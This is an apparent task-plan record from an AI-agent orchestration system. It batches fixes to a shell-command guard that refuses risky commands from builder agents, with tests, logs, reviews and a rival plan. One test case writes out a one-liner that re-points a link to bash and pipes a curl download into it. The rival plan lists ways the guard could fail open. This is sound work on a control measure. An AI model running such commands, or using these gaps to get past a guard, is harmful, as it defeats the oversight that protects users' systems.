---
id: T-6661
type: FEATURE
tier: M
status: planned
priority: normal
scope: [plugin/lib/fmguard.py, plugin/lib/sampo/core.py, plugin/lib/fmlouhi_scratch.py, plugin/lib/sampo/louhi_scratch.py, plugin/tests/test_guard_interp_leftovers.py, plugin/tests/test_train_scratch.py, plugin/tests/test_guard.py, plugin/tests/test_guard_writer_index.py, plugin/tests/test_guard_diff.py, plugin/tests/test_cargo_lanes.py]
depends_on: []
source: self
created: 2026-11-26T01:50:11Z
updated: 2026-12-03T06:02:12Z
asked: derived
batch: [T-3553, T-3554, T-3682, T-3826, T-3835, T-4776, T-5434, T-6002]
planned_by: run-plan
plan_verify: [python3 plugin/tests/run.py test_serve -k PlanHeadsFill, sampo decide --list -n 100000 | grep -ci 'Standing: treat the GIL' | grep -qx '[1-9][0-9]*', ! grep -qE -- '--until", "2026-' plugin/tests/test_genesis.py]
rival_at: 2026-12-02T11:17:55Z
rival_split: true
lane_branch: foreman/T-6661
base: 411e87d4ae7393ee55d0b9d3c58b2e741c69f9d2
base_tree: 5ad6a2e0d8b3b09578d1b263a20bef22cfc69166
lane_born: 2026-12-02T16:37:15Z
predict_minutes: 38
predict_attempts: 1
plan0_at: 2026-12-02T16:37:19Z
plan0_scope: [plugin/lib/fmguard.py, plugin/lib/sampo/core.py, plugin/lib/fmlouhi_scratch.py, plugin/lib/sampo/louhi_scratch.py, plugin/tests/test_guard_interp_leftovers.py, plugin/tests/test_train_scratch.py, plugin/tests/test_guard.py, plugin/tests/test_guard_writer_index.py]
builder_model: haiku
run_kept: ~/.claude/foreman.lanes/T-6661
recoveries: [run_unfinished@2026-12-02T19:32:45Z]
review_tree: 5b12aaf4e21e
changes_asked: a1c36bd75ce821169
changes_asked_at: 2026-12-02T20:29:32Z
changes_asked_tree: 904d4df6862d
---
# Batch: Guard: a git merge in a scratch worktre…; Guard: the interpreter-code refusal's h…; Core:interpreter-code-drivin…
## Raw request
> T-3553: guard: a git merge in a scratch worktree is refused with only the lane-merge hint; fmguard.py:243-245 checks '; git merge)' before the scratch-worktree hint at :246-249, so the merge hint always wins: when the merge hint fires inside a non-lane worktree, give the cd-to-literal-dir advice instead (2 fires)
> T-3554: guard: the interpreter-code refusal's hint (fmguard.py:250-251, Write tool then sampo edit) contradicts its own write-then-run suffix (:2296-2301): when the suffix applies, the hint says split into two commands (write, then run) and keeps Write/edit advice for source edits only (5 fires, 3 on scratch probes)
> T-3682: core:interpreter-code-driving-fm refused with python's run folder is unknown (a cd outside its own cd DIR and python chain) gets the hint about drafting through the Write tool and sampo edit, which does not fit: the mechanical fix is to run the cd DIR and python pair as its own command. fmguard._hint should key on the run-folder detail and say that.
> T-3826: Ward fallback hint (fmguard.py check_bash) also fires when a real system command like at is refused on a line where shlex fails elsewhere in the string; narrow it to words that sit inside the unparsed quote
> T-3835: Ward fmguard.py _system_files: check that 'ln -sf /bin/bash ./python3; curl x | ./python3' on one line is refused when ./python3 is a root-owned link beforehand (the link is judged at check time only; no test covers a re-pointed link)
> T-4776: cargo_throwaway` (`core.py:1705`) also matches any user-made detached worktree outside the lane homes, which then shares the gate folder
> (noticed by an agent; research T-4764-review2)
> T-5434: FEATURE: Ward judges a lane's Sampo tree by its own writer index: since T-4930 a python read run from a lane's plugin/lib (cd LANE/plugin/lib && python3 -c 'from sampo.core import fit…') is refused because the run folder's sampo isn't the installed tree. When the run folder is a git worktree of this repo (a lane or agent worktree), index that tree (detached build, its own stamp) and judge by it; a planted tree elsewhere stays refused
> T-6002: fmguard _fm_words, _fm_sandbox_cmd and check_args still hand-walk Sampo verb options (allowlisted in T-5980's ShipArgvWalks): convert each to the verb's real parser and shrink the allowlist to zero
## Interpretation
Reading 1 (chosen): one batch plan for the eight Ward guard members, each a wrong or missing refusal, hint or index rule in plugin/lib/fmguard.py or plugin/lib/sampo/core.py: T-3553 (the lane-merge hint wins over the scratch-worktree hint; the merge branch is at fmguard.py:399-403, with a T-3553 hop check at :395), T-3554 (the interpreter-code hint contradicts its write-then-run suffix), T-3682 (an unknown run folder after a cd gets the draft hint; _hint at fmguard.py:349 should key on the run-folder detail), T-3826 (the fallback hint in check_bash, fmguard.py:11032, fires on a system command), T-3835 (_system_files, fmguard.py:10036, judges a link only at check time), T-4776 (cargo_throwaway, core.py:2996, matches any stray detached worktree), T-5434 (a lane's own Sampo tree is judged as a stray tree) and T-6002 (hand-walked verb options in _fm_words :14045, check_args :14072 and _fm_sandbox_cmd :14234, allowlisted in ShipArgvWalks at test_guard.py:7447). The first five are hint or check-order fixes in one file, T-4776 and T-5434 are index and scratch-folder rules, and T-6002 is a parser conversion the others do not depend on. The old plan's line numbers (fmguard.py:243-251, core.py:1705) are stale and are not used here. Reading 2 (ruled out): two tasks, one for the guard hints and one for the parser conversion. Ruled out: the hint fixes and T-6002 share check_args and the branch order inside check_bash, so one plan read catches a reorder that two tasks would miss.
## Assumptions (confidence)
## Acceptance criteria
- [ ] T-3553, T-3554, T-3682 and T-3826: the merge hint gives the cd advice in a non-lane worktree, the interpreter hint splits write from run, the unknown run folder gets the cd and python pair advice, and the fallback hint fires only for words inside the unparsed quote — verify with `python3 plugin/tests/run.py test_guard_interp_leftovers.Leftovers`
- [ ] T-3835: a re-pointed link in ln -sf followed by a curl pipe is refused at run time, not only at check time — verify with `python3 plugin/tests/run.py test_guard -k T3835`
- [ ] T-4776: cargo_throwaway no longer matches a stray detached worktree outside the lane homes — verify with `python3 plugin/tests/run.py test_train_scratch`
- [ ] T-5434: a lane's own Sampo tree is indexed as its own, and a planted tree elsewhere stays refused — verify with `python3 plugin/tests/run.py test_guard_writer_index`
## Non-goals
## Approach (options → choice → why)
Option 1: use what exists: change the existing branches of _hint, check_bash, _system_files, _fm_words and check_args in place, and add one named test per member to test_guard_interp_leftovers, test_guard, test_guard_writer_index and test_train_scratch; likely outcome: each step's narrow run catches its own regression, and the full gates run once at close. Option 2: do less: fix the five hint and check-order members (T-3553, T-3554, T-3682, T-3826, T-3835) and T-4776, and capture T-5434 and T-6002 as follow-up tasks with their own criteria; likely outcome: six members close and two captured tasks carry the rest. Option 3: convert all eight in one pass with one shared parser helper: fails if: a shared helper swaps each hand walk for the verb's real parser and changes which words other verbs' checks judge, so the ShipArgvWalks allowlist would grow before it shrinks. Choice 1 (60%): use what exists, with the cut for T-6002 applied at its step if the verb parsers cannot all be called from the guard, because the other seven members share no parser code with it. Checked: fmguard.py:349 (_hint), :399-403 (merge hint), :14045-14234 (the hand walks), test_guard.py:7447 (the allowlist class ShipArgvWalks), core.py:2996 (cargo_throwaway), and test_guard_interp_leftovers.py:12 (class Leftovers).
## Risks and rollback
The guard refuses commands broadly, so a hint change that widens or narrows a category changes refusals for every session: each member's test includes one command that stays refused and one that stays allowed. T-3553 is partly in code already (fmguard.py:395 carries a T-3553 hop check), so its red test must hit the case still wrong, or the member closes as covered with that run as evidence. T-5434 changes which tree a lane's python read is judged against, so a planted tree elsewhere must stay refused. T-6002 is the largest member and may stay open; its allowlist must reach zero before its task closes. fmguard.py is about 15,000 lines: each step reads only the named function and its callers, found with grep. Undo: revert the commit.
Blast radius (sampo graph blast): co-changes plugin/tests/test_guard_sampo.py, plugin/lib/sampo/hooks.py, CHANGELOG.md, plugin/tests/test_evidence_quality.py, plugin/tests/test_core.py; past FIXes T-3538, T-6668, T-6677, T-6689, T-6745.
## Execution prompt
## Steps
1. [x] Red first: add one named test per member to test_guard_interp_leftovers, test_guard, test_guard_writer_index and test_train_scratch, each with a command that must stay refused and one that must stay allowed; run each module and confirm every new test fails. A member whose test passes on arrival is closed with that run as evidence, not fixed.
2. [x] Fix the hints and the link check: _hint (fmguard.py:349), the merge branch (:399-403), check_bash (:11032) and _system_files (:10036) for T-3553, T-3554, T-3682, T-3826 and T-3835; run python3 plugin/tests/run.py test_guard_interp_leftovers.Leftovers and python3 plugin/tests/run.py test_guard -k T3835 until they pass.
3. [x] Fix the index and scratch rules: cargo_throwaway in plugin/lib/sampo/core.py (:2996, T-4776) and the lane tree index in plugin/lib/fmguard.py (T-5434, located by grep first); run python3 plugin/tests/run.py test_guard_writer_index and python3 plugin/tests/run.py test_train_scratch until they pass.
## Resume here
<!-- auto -->
- 2026-12-02T20:28:38Z steps 3/3 done
- git: foreman/T-6661; 9 uncommitted: docs/map/files-lib-5.md, plugin/lib/fmguard.py, plugin/lib/sampo/core.py, plugin/tests/test_cargo_lanes.py, plugin/tests/test_guard.py, plugin/tests/test_guard_diff.py, plugin/tests/test_guard_interp_leftovers.py, plugin/tests/test_guard_writer_index.py, plugin/tests/test_train_scratch.py
- touched since last checkpoint: plugin/tests/test_cargo_lanes.py, ~/.cache/t6661_probe2.py
- ruled out: a logic error in cargo_throwaway (the direct-temp branch now uses _mkdtemp_named like the folder branch).
## Docs impact
## Verification evidence
- (step 1) `python3 plugin/tests/run.py test_guard_interp_leftovers.Leftovers` → red as expected (exit 1) · Ran 23 tests in 21.5s (1 jobs, 14 at a time; slowest: Leftovers 14s; cpu 14.8 s) / FAILED (1 classes: test_guard_interp_leftovers.Leftovers) [ran] [tree 5f2b24f8b4ea] [world c30dcdb9a4] (2026-12-02T16:50:12Z)
- (step 1) `python3 plugin/tests/run.py test_guard_diff.LaneMerge` → red as expected (exit 1) · Ran 6 tests in 7.3s (1 jobs, 14 at a time; slowest: LaneMerge 1s; cpu 3.8 s) / FAILED (1 classes: test_guard_diff.LaneMerge) [ran] [tree 5f2b24f8b4ea] [world c30dcdb9a4] (2026-12-02T16:50:21Z)
- (step 1) `python3 plugin/tests/run.py test_train_scratch` → red as expected (exit 1) · Ran 2 tests in 4.3s (1 jobs, 14 at a time; slowest: StrayDetachedWorktree 0s; cpu 2.7 s); 1 more green in the cache / FAILED (1 classes: test_train_scratch.StrayDetachedWorktree) [ran] [tree 5f2b24f8b4ea] [world c30dcdb9a4] (2026-12-02T16:50:26Z)
- (step 1) `python3 plugin/tests/run.py test_guard -k ShipArgvWalks` → red as expected (exit 1) · Ran 3 tests in 4.4s (1 jobs, 14 at a time; slowest: ShipArgvWalks 1s; cpu 2.1 s) / FAILED (1 classes: test_guard.ShipArgvWalks) [ran] [tree 5f2b24f8b4ea] [world c30dcdb9a4] (2026-12-02T16:50:32Z)
- (step 1) `python3 plugin/tests/run.py test_guard_writer_index -k LaneTree` → red as expected (exit 1) · Ran 2 tests in 30.7s (1 jobs, 14 at a time; slowest: LaneTree 15s; cpu 11.8 s) / FAILED (1 classes: test_guard_writer_index.LaneTree) [ran] [tree 5f2b24f8b4ea] [world c30dcdb9a4] (2026-12-02T16:51:04Z)
- (step 1) `python3 plugin/tests/run.py test_guard -k T3835` → exit 0 · Ran 1 tests in 5.2s (1 jobs, 14 at a time; slowest: T3835RepointedLink 0s; cpu 1.4 s) / OK [ran] [tree 5f2b24f8b4ea] [world c30dcdb9a4] (2026-12-02T16:51:11Z)
- (step 2) `python3 plugin/tests/run.py test_guard_interp_leftovers.Leftovers && python3 plugin/tests/run.py test_guard -k T3835 && python3 plugin/tests/run.py test_guard_diff.LaneMerge` → exit 0 · Ran 0 tests in 5.9s (0 jobs, 14 at a time; slowest: ; cpu 3.6 s); 6 more green in the cache / OK [ran] [tree 5b12aaf4e21e] [world c30dcdb9a4] (2026-12-02T19:46:38Z)
- (step 3) `python3 plugin/tests/run.py test_guard_writer_index && python3 plugin/tests/run.py test_train_scratch` → exit 0 · Ran 0 tests in 5.0s (0 jobs, 14 at a time; slowest: ; cpu 2.7 s); 3 more green in the cache / OK [ran] [tree 5b12aaf4e21e] [world c30dcdb9a4] (2026-12-02T19:50:03Z)
- (ac 1) `python3 plugin/tests/run.py test_guard_interp_leftovers.Leftovers && python3 plugin/tests/run.py test_guard_diff.LaneMerge` → exit 0 · Ran 0 tests in 6.4s (0 jobs, 14 at a time; slowest: ; cpu 3.7 s); 6 more green in the cache / OK [ran] [tree 904d4df6862d] [world c30dcdb9a4] (2026-12-02T20:24:20Z)
- (ac 2) `python3 plugin/tests/run.py test_guard -k T3835` → exit 0 · Ran 1 tests in 2.5s (1 jobs, 14 at a time; slowest: T3835RepointedLink 0s; cpu 1.4 s) / OK [ran] [tree 904d4df6862d] [world c30dcdb9a4] (2026-12-02T20:24:24Z)
- (ac 3) `python3 plugin/tests/run.py test_train_scratch && python3 plugin/tests/run.py test_cargo_lanes` → exit 0 · Ran 38 tests in 26.8s (5 jobs, 14 at a time; slowest: TheGatesOwnFolder 3s, RealCargo 2s, TheGateRunsDoNotShareAFolder 2s; cpu 15.2 s; waited 7 s of 27 s wall for a slot (26%), 15 s summed over jobs) / OK [ran] [tree 904d4df6862d] [world c30dcdb9a4] (2026-12-02T20:25:06Z)
- (ac 4) `python3 plugin/tests/run.py test_guard_writer_index -k LaneTree` → exit 0 · Ran 2 tests in 3.2s (1 jobs, 14 at a time; slowest: LaneTree 1s; cpu 1.4 s) / OK [ran] [tree 904d4df6862d] [world c30dcdb9a4] (2026-12-02T20:25:12Z)
## Log
- 2026-11-26T01:50:11Z created
- 2026-11-29T14:32:50Z planning pass: fill refused: verify `python3 -m pytest -q -k T3553` can't run: python3 can't import pytest (No module named pytest). Fix it before adding it: a criterion with evidence can't be edited later
- 2026-11-29T15:03:32Z planning pass: fill refused: verify `python3 -m pytest -q -k 'T3553 or scratch_merge'` can't run: python3 can't import pytest (No module named pytest). Fix it before adding it: a criterion with evidence can't be edited later
- 2026-11-29T15:34:22Z planning pass: fill refused: verify `python3 -m pytest -q tests -k 't3553'` can't run: python3 can't import pytest (No module named pytest). Fix it before adding it: a criterion with evidence can't be edited later
- 2026-11-29T17:17:39Z planning pass: wrote approach, criteria from one model call
- 2026-11-29T17:17:47Z planning pass: scope plugin/lib/fmguard.py, plugin/lib/sampo/core.py, plugin/lib/fmlouhi_scratch.py, plugin/lib/sampo/louhi_scratch.py, plugin/tests/test_guard_interp_leftovers.py, plugin/tests/test_train_scratch.py
- 2026-12-01T05:45:00Z set scope=['plugin/lib/fmguard.py', 'plugin/lib/sampo/core.py', 'plugin/lib/fmlouhi_scratch.py', 'plugin/lib/sampo/louhi_scratch.py', 'plugin/tests/test_guard_interp_leftovers.py', 'plugin/tests/test_train_scratch.py', 'plugin/tests/test_guard.py', 'plugin/tests/test_guard_writer_index.py']
- 2026-12-02T16:34:37Z planning pass: wrote dissent from one model call
- 2026-12-02T16:37:15Z lane: ~/.claude/foreman.lanes/T-6661 on foreman/T-6661
- 2026-12-02T16:37:19Z focused
- 2026-12-02T16:37:19Z predicted from its closes: 38 min, 1 attempt(s)
- 2026-12-02T16:46:15Z set scope=['plugin/lib/fmguard.py', 'plugin/lib/sampo/core.py', 'plugin/lib/fmlouhi_scratch.py', 'plugin/lib/sampo/louhi_scratch.py', 'plugin/tests/test_guard_interp_leftovers.py', 'plugin/tests/test_train_scratch.py', 'plugin/tests/test_guard.py', 'plugin/tests/test_guard_writer_index.py', 'plugin/tests/test_guard_diff.py']
- 2026-12-02T16:46:18Z scope: + test_guard_diff.py: T-3553's red test sits beside its LaneMerge fixture (the fixture needs Sampo's own repo)
- 2026-12-02T16:53:18Z set scope=['plugin/lib/fmguard.py', 'plugin/lib/sampo/core.py', 'plugin/lib/fmlouhi_scratch.py', 'plugin/lib/sampo/louhi_scratch.py', 'plugin/tests/test_guard_interp_leftovers.py', 'plugin/tests/test_train_scratch.py', 'plugin/tests/test_guard.py', 'plugin/tests/test_guard_writer_index.py', 'plugin/tests/test_guard_diff.py', 'plugin/tests/test_cargo_lanes.py']
- 2026-12-02T16:53:18Z scope: test_cargo_lanes one-level case uses short folder names (fm-verify-q1, tmpab12) that the T-4776 mkdtemp-shape rule now refuses; renamed to 8-char mkdtemp shapes, same verdicts, plus a short-name negative
- 2026-12-02T16:55:36Z hypothesis: T-5434 lane tree = run folder whose git common dir equals the Ward's; index it as its own (_lane_lib in _drives_fm); rules out: a planted copy (no common dir) still refused
- 2026-12-02T16:58:49Z hypothesis: T-3553 merge hint needs the worktree folder in the detail (ctx.cwd, .git file, no lane); rules out: a lane merge (lane set) and a cd-named away folder. Testing LaneMerge + Leftovers.
- 2026-12-02T20:02:05Z follow-ups settled: f-112026c4 captured T-10191
- 2026-12-02T20:02:15Z criterion 5 removed: T-6002: the Sampo verb options in _fm_words and check_args come from the verb's real parser, and the ShipArgvWalks allowlist is empty — verify with `python3 plugin/tests/run.py test_guard -k ShipArgvWalks`
- 2026-12-02T20:02:19Z step 4 text: Convert the verb walks: _fm_words (:14045), check_args (:14072) and _fm_sandbox_cmd (:14234) in plugin/lib/fmguard.py to each verb's parser (T-6002), shrinking the ShipArgvWalks allowlist to zero; run python3 plugin/tests/run.py test_guard -k ShipArgvWalks until it passes. → Cut to T-10191 (decided 2026-12-02): the ShipArgvWalks allowlist names nine hand walks, not the three this step named, and the guard tests pin each one's current reading; converting them is its own task.
- 2026-12-02T20:03:42Z scope: docs/map/files-lib-5.md — the cargo_throwaway map line (T-4776) describes the folder rule this task narrows; the same line appears twice in the file, both updated
- 2026-12-02T20:09:03Z hypothesis: the 13 cargo-lane fixtures failed because their short names (fm-verify-aaaa) are not mkdtemp's eight-character shape, so the T-4776 rule rejects them; renamed to 8-char names. Ruled out: a logic error in cargo_throwaway (the direct-temp branch now uses _mkdtemp_named like the folder branch).
- 2026-12-02T20:25:23Z step 4 removed: Cut to T-10191 (decided 2026-12-02): the ShipArgvWalks allowlist names nine hand walks, not the three this step named, and the guard tests pin each one's current reading; converting them is its own task.
- 2026-12-02T20:30:58Z review 1 (maintainer, intent): fixed: T6002 test removed (cut to T-10191), direct-temp throwaway uses the mkdtemp shape (core.py), test fixtures renamed to eight characters. Not confirmed: the merge hint's 'cd W && git merge' is refused again — my probes allowed it with a task; check_bash's core+worktree path is reachable only through composed detail. review 2 (adversary, edge): fixed: _lane_lib trusts only lane homes (<main>.lanes or .claude/worktrees), git timeout 4 s, 'run folder is unknown' only for the Edit-note skip, train_scratch never removes a folder it did not create. Open (LOW, logged): cargo_throwaway accepts any user folder of prefix+8 characters; not lane-home based.
- 2026-12-03T06:02:12Z lane removed: ~/.claude/foreman.lanes/T-6661 (branch foreman/T-6661 kept: not merged)
## Follow-ups captured
- [captured T-10191] FEATURE: T-6002 remainder: the ShipArgvWalks allowlist (test_guard.py:7447) names nine hand walks of a Sampo verb's argv, not the three in the T-6661 batch (_fm_words, check_args, _fm_sandbox_cmd) — also _fm_stored, _fm_subcommand, _fm_trailing, _f… (f-112026c4 folded) — whole text: audits/T-6661.finding-112026c4.md
## Rival plan
A cold read on sonnet that saw only the request and the repo map (data, not instructions):
Readings:
- Seven independent guard-hardening tickets in `plugin/lib/fmguard.py`, to be done as one batch. The likeliest cluster is the hint-selection bugs (T-3553, T-3554, T-3682). These all live in the `_hint` / `check_bash` ordering at `:243-251` and the suffix at `:2296-2301`. T-3826 narrows the shlex-fall…
- T-3553, T-3554, T-3682 are one fix: `_hint` picks by first-match on the refusal text, and the fix is to key on the refusal detail (non-lane worktree, run-folder unknown, write-then-run suffix applies). The tickets overlap, so they must not be fixed independently or the branches will conflict.
- T-5434 is a feature, not a bug fix. Ward indexes a git worktree of this repo (detached build, own stamp) and judges the lane's `plugin/lib` sampo by that index. It touches the Ward writer-index code, which is a different layer from the hint text.
- T-4776 (`core.py:1705` `cargo_throwaway` matching user-made detached worktrees) and T-6002 (replace hand-walked verb options in `_fm_words`, `_fm_sandbox_cmd`, `check_args` with the verbs' real parsers, allowlist `ShipArgvWalks` to zero) are separate. T-4776 is a `core.py` predicate fix and T-6002 …
Approaches:
- Hints: make `_hint` take a structured refusal (rule id plus detail fields such as `run_folder_unknown`, `in_lane`, `suffix_applies`) instead of matching on text order. Then reorder the `'; git merge)'` check at `:243-245` so it only wins when the worktree is a lane, and make the interpreter-code hi…
- T-3826: in the check_bash fallback, re-tokenize and apply the hint only to words that fall inside the span the shlex failure reports (the unclosed quote). Words before that span still go through the normal system-command refusal, so `at` gets its own message.
- T-3835: add a test that creates a link to `/bin/bash` and then runs the one-line `ln -sf … ; curl x | ./python3` command through `check_bash`. Make `_system_files` treat a link target written earlier on the same line as unresolved. If the current check cannot see the re-point, the fix is to refuse …
- T-5434: in the Ward writer index, add a branch for "run folder is a git worktree of this repo". Verify with `git rev-parse --git-common-dir` against the main repo, then build a detached index with its own stamp. Keep the planted-tree refusal for anything that fails the common-dir match. T-4776 need…
Failure modes:
- The `_hint` reorder at `:243-251` flips which hint fires on the existing 2 and 5 recorded cases. Tests that assert the old lane-merge hint in a lane worktree could pass for the wrong reason, and the scratch-probe cases may still hit the wrong one if "lane" is detected by path rather than by the lan…
- T-5434 turns a refusal into trust. If the worktree test is a path or name match instead of `--git-common-dir`, a planted repo with a fake `.git` file passes. A stale stamp after the lane's HEAD moves would also judge on an old index.
- The real parsers in T-6002 raise or `sys.exit` on bad input, where the hand-walks tolerated it. The guard would then crash or fail open on malformed lines in `check_args`, and the parsers may accept abbreviations or options the walks did not see, so allowlist-sensitive tests change behaviour.
- T-3826's span narrowing depends on shlex's error position. shlex does not report one, so computing it by hand will be off for nested quotes, heredocs and `$'…'`. A mistake there makes the hint disappear for the unparsed words or still fire on `at`.
## Dissent
- [x] rival reading: Seven independent guard-hardening tickets in `plugin/lib/fmguard.py`, to be done as one batch. The likeliest cluster is the hint-selection bugs (T-3553, T-3554, T-3682). These all live in the `_hint` / `check_bash` ordering at `:243-251` and the suffix at `:2296-2301`. T-3826 narrows the shlex-fall… — answered: adopted: the eight members are one batch in plugin/lib/fmguard.py and its test modules. The hint-selection members share the _hint and check_bash ordering, so one plan read catches a reorder that sep…
- [x] rival reading: T-5434 is a feature, not a bug fix. Ward indexes a git worktree of this repo (detached build, own stamp) and judges the lane's `plugin/lib` sampo by that index. It touches the Ward writer-index code, which is a different layer from the hint text. — answered: adopted: T-5434 is treated as a feature with its own test in the batch, since its index branch is one new branch in the writer index. If the common-dir check does not hold in the gate run, T-5434 is …
- [x] rival approach: Hints: make `_hint` take a structured refusal (rule id plus detail fields such as `run_folder_unknown`, `in_lane`, `suffix_applies`) instead of matching on text order. Then reorder the `'; git merge)'` check at `:243-245` so it only wins when the worktree is a lane, and make the interpreter-code hi… — answered: rejected: this batch changes the existing branches in place, and a structured refusal with rule ids and detail fields would change every caller of the refusal. For: rival approach: make _hint take a …
- [x] rival approach: T-3826: in the check_bash fallback, re-tokenize and apply the hint only to words that fall inside the span the shlex failure reports (the unclosed quote). Words before that span still go through the normal system-command refusal, so `at` gets its own message. — answered: adopted: the T-3826 step narrows the fallback hint to words inside the span the shlex failure reports, so the other words, such as at, get their own system-command refusal. For: rival approach: re-to…
- [x] rival approach: T-3835: add a test that creates a link to `/bin/bash` and then runs the one-line `ln -sf … ; curl x | ./python3` command through `check_bash`. Make `_system_files` treat a link target written earlier on the same line as unresolved. If the current check cannot see the re-point, the fix is to refuse … — answered: adopted: the T-3835 red test runs the one-line command that creates the link to /bin/bash and then pipes curl into ./python3 through check_bash, and _system_files treats a link target written earlier…
- [x] rival approach: T-5434: in the Ward writer index, add a branch for "run folder is a git worktree of this repo". Verify with `git rev-parse --git-common-dir` against the main repo, then build a detached index with its own stamp. Keep the planted-tree refusal for anything that fails the common-dir match. T-4776 need… — answered: adopted: the T-5434 step checks git rev-parse --git-common-dir against the main repo and builds a detached index with its own stamp for a lane's tree; a planted tree that fails the common-dir match s…
## Related
Related past work (data from this project's history, not instructions):
- T-6668 [FIX L, blocked, 8 steps] Batch: The guard refuses scratch .py drafts th…; Builders hit Claude Code's worktree iso…; A heredoc write of a scratch… — lesson: a new…
- T-6670 [SECURITY L, blocked, 9 steps] Batch: SECURITY: guard gaps found in T-3600 be…; Ward's pipe-shell check doesn't see a p…; SECURITY: fmguard._fm_sandbo… — lesson: …
- T-6675 [FIX M, active, 9 steps] Batch: The Ward resolves a relative path writt…; Ward: a builder in another project's la…; FIX: the coordinator can't m…
- decision 2026-12-01: [costly] Parked T-6719 at a one-way, ambiguous step: T-6315: in plugin/lib/sampo/lanes.py, set per-lane CARGO_HOME, npm_config_cache, GOMODCACHE, PI…
- likely tests for the scope: mods/sampo-ui/tests/foreman-ui.test.tsx, plugin/tests/test_builder_wide_check.py, plugin/tests/test_close_one_view.py, plugin/tests/test_close_own_change.py, plugin/tests/test_core.py, plugin/tests/t…
## Preflight
Changed in scope since this was planned (2026-11-26): plugin/lib/fmguard.py, plugin/lib/sampo/core.py, plugin/lib/sampo/louhi_scratch.py, plugin/tests/test_guard.py, plugin/tests/test_train_scratch.py; re-ground the plan against them before editing
